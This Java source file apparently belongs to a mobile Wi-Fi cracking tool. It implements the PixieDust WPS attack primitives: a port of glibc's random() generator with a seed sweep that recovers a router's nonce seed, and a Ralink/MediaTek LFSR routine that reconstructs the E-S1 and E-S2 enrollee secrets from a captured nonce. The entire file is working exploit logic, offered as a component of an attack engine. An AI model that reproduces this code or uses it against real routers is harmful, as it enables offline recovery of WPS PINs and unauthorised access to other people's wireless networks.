package com.opx.oss.engine.crack;

/**
 * Weak-PRNG primitives behind PixieDust, ported from the reference algorithms: glibc's
 * TYPE_3 additive generator (the RTL819x enrollee nonce source) and the Ralink/MediaTek
 * Galois LFSR (also MediaTek's {@code RandomByte()}). Pure functions over ints and bytes.
 *
 * <p>The eCos LCG modes are deliberately not ported: their seed sweep is 2^25 against a
 * captured nonce, slow on a phone and experimental in the reference.
 */
public final class Prng {

    private static final long U32 = 0xFFFFFFFFL;
    private static final long GLIBC_MODULUS = 0x7FFFFFFFL;
    private static final int RALINK_TAP = 0x80000057;
    private static final int RALINK_TOP_BIT = 0x80000000;

    private Prng() {
    }

    // ------------------------------------------------------- glibc random() TYPE_3

    /** The 31 seeded words, as unsigned 32-bit values in longs. */
    private static long[] glibcSeededWords(long seed) {
        long value = seed & U32;
        if (value == 0) value = 1;
        if (value >= 0x80000000L) value -= 0x100000000L;
        long[] words = new long[348];
        words[0] = value & U32;
        for (int i = 1; i < 31; i++) {
            value = Math.floorMod(16807L * value, GLIBC_MODULUS);
            words[i] = value & U32;
        }
        // Indices 31..33 copy word[i-31]; from 34 the additive recurrence runs. The first
        // output word is index 344 (34-word fill plus 31*10 warm-up discards in glibc).
        for (int i = 31; i < words.length; i++) {
            if (i < 34) {
                words[i] = words[i - 31];
            } else {
                words[i] = (words[i - 31] + words[i - 3]) & U32;
            }
        }
        return words;
    }

    /** Output word 0 on its own, as a cheap pre-filter for a seed sweep. */
    public static int glibcFirstWord(long seed) {
        return (int) (glibcSeededWords(seed)[344] >> 1);
    }

    /** The 16-byte nonce a glibc-seeded enrollee emits: four random() words, big-endian. */
    public static byte[] glibcNonce(long seed) {
        long[] words = glibcSeededWords(seed);
        byte[] out = new byte[16];
        for (int k = 0; k < 4; k++) {
            long word = words[344 + k] >> 1;
            out[k * 4] = (byte) (word >>> 24);
            out[k * 4 + 1] = (byte) (word >>> 16);
            out[k * 4 + 2] = (byte) (word >>> 8);
            out[k * 4 + 3] = (byte) word;
        }
        return out;
    }

    /** Scans the inclusive seed range downwards for the seed whose nonce is {@code eNonce}. */
    public static Long findGlibcNonceSeed(byte[] eNonce, long start, long end) {
        if (eNonce == null || eNonce.length != 16) return null;
        long firstWord = ((eNonce[0] & 0xFFL) << 24) | ((eNonce[1] & 0xFFL) << 16)
                | ((eNonce[2] & 0xFFL) << 8) | (eNonce[3] & 0xFFL);
        long high = Math.max(start, end);
        long low = Math.min(start, end);
        for (long seed = high; seed >= low; seed--) {
            if ((glibcFirstWord(seed) & U32) == firstWord
                    && java.util.Arrays.equals(glibcNonce(seed), eNonce)) {
                return seed;
            }
            if (seed == low) break;
        }
        return null;
    }

    // ------------------------------------------------------- Ralink / MediaTek LFSR

    private static int ralinkShiftInBit(int sreg, int bit) {
        if (bit != 0) return ((sreg << 1) ^ RALINK_TAP) | 1;
        return sreg << 1;
    }

    /** One forward step packed as bit in bit 32 plus the next state in the low 32. */
    private static long ralinkStepForward(int sreg) {
        if ((sreg & 1) != 0) {
            long next = ((sreg ^ RALINK_TAP) >>> 1) | RALINK_TOP_BIT;
            return (1L << 32) | (next & U32);
        }
        return (sreg >>> 1) & U32;
    }

    private static int readByteForward(int sreg, int[] stateOut) {
        int value = 0;
        int state = sreg;
        for (int i = 0; i < 8; i++) {
            long packed = ralinkStepForward(state);
            int bit = (int) (packed >>> 32);
            value = (value << 1) | bit;
            state = (int) packed;
        }
        stateOut[0] = state;
        return value;
    }

    private static int readByteBackward(int sreg, int[] stateOut) {
        int value = 0;
        int state = sreg;
        for (int position = 0; position < 8; position++) {
            int bit = (state >>> 31) & 1;
            value |= bit << position;
            state = ralinkShiftInBit(state, bit);
        }
        stateOut[0] = state;
        return value;
    }

    private static int ralinkRestoreByte(int sreg, int value) {
        int state = sreg;
        for (int position = 0; position < 8; position++) {
            state = ralinkShiftInBit(state, (value >>> position) & 1);
        }
        return state;
    }

    /** {@code nbytes} of LFSR output taken forwards from state {@code sreg}. */
    public static byte[] ralinkForwardStream(int sreg, int nbytes) {
        byte[] out = new byte[nbytes];
        int state = sreg;
        int[] next = new int[1];
        for (int i = 0; i < nbytes; i++) {
            out[i] = (byte) readByteForward(state, next);
            state = next[0];
        }
        return out;
    }

    private static byte[] readBlockBackward(int sreg, int[] stateOut) {
        byte[] block = new byte[16];
        int state = sreg;
        int[] next = new int[1];
        for (int index = 15; index >= 0; index--) {
            block[index] = (byte) readByteBackward(state, next);
            state = next[0];
        }
        stateOut[0] = state;
        return block;
    }

    private static byte[] readBlockForward(int sreg, int[] stateOut) {
        byte[] block = new byte[16];
        int state = sreg;
        int[] next = new int[1];
        for (int i = 0; i < 16; i++) {
            block[i] = (byte) readByteForward(state, next);
            state = next[0];
        }
        stateOut[0] = state;
        return block;
    }

    /**
     * Secret pairs produced before and after {@code eNonce} in one continuous LFSR stream:
     * {@code {{E-S1, E-S2} backward, {E-S1, E-S2} forward}}, or {@code null} when the nonce
     * is not a plausible stream block.
     */
    public static byte[][][] ralinkRecoverPairs(byte[] eNonce) {
        if (eNonce == null || eNonce.length != 16) return null;
        int sreg = 0;
        for (int i = eNonce.length - 1; i >= 0; i--) {
            sreg = ralinkRestoreByte(sreg, eNonce[i] & 0xFF);
        }
        int nonceEnd = sreg;
        int[] next = new int[1];
        byte[] nonce = readBlockForward(nonceEnd, next);
        if (!java.util.Arrays.equals(nonce, eNonce)) return null;
        int afterNonce = next[0];
        byte[] eS2 = readBlockBackward(sreg, next);
        int beforeS2 = next[0];
        byte[] eS1 = readBlockBackward(beforeS2, next);
        byte[] eS1Forward = readBlockForward(afterNonce, next);
        int afterS1 = next[0];
        byte[] eS2Forward = readBlockForward(afterS1, next);
        return new byte[][][]{{eS1, eS2}, {eS1Forward, eS2Forward}};
    }
}
